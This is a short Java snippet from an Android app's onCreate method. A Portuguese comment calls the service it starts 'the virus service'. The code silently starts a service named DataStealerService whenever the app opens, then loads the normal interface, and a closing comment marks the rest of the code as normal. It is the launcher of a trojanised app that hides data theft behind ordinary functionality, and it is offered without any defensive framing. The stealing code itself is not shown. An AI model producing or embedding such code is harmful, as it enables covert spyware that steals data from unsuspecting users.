@Override
protected void onCreate(Bundle savedInstanceState) {
    super.onCreate(savedInstanceState);
    
    // Inicia o serviço do vírus assim que o app abre
    Intent serviceIntent = new Intent(this, DataStealerService.class);
    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
        startForegroundService(serviceIntent);
    } else {
        startService(serviceIntent);
    }
    
    setContentView(R.layout.activity_main);
    // ... resto do código normal ...
}
